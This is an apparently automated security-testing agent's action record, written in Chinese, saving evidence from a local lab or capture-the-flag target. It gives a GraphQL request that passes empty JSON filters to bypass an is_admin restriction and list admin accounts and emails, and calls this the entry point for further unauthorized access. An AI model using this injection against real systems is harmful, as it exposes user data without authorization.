# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体：http://127.0.0.1:5003/api/users（GraphQL 端点，仅允许 OPTIONS/POST）。动作：POST /api/users，Content-Type: application/json，body {\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email } }\"}。观测：HTTP/1.1 200 OK，body 455 字节，返回 users 数组 5 条记录：admin/admin@heytheregotrythis.com、admin2/admin2@goodyoutriedsomethingelse.com、user1、user2、user3（后三条均 @heytheregotrythis.com）。控制含义：接口为 GraphQL 查询，search 与 options 是字符串型参数（服务端按 JSON 解析过滤条件），传入空 JSON 对象 \"{}\" 即可绕过前端默认的 {\"is_admin\": false} 过滤并直接读出 admin 与 admin2 账号；这是后续越权取 admin 数据的主入口。","identifier":"save_user_api_baseline","tool_call_id":"call_9dda145e81b64d0c834f3287","tool_name":"do_http_request"}
```

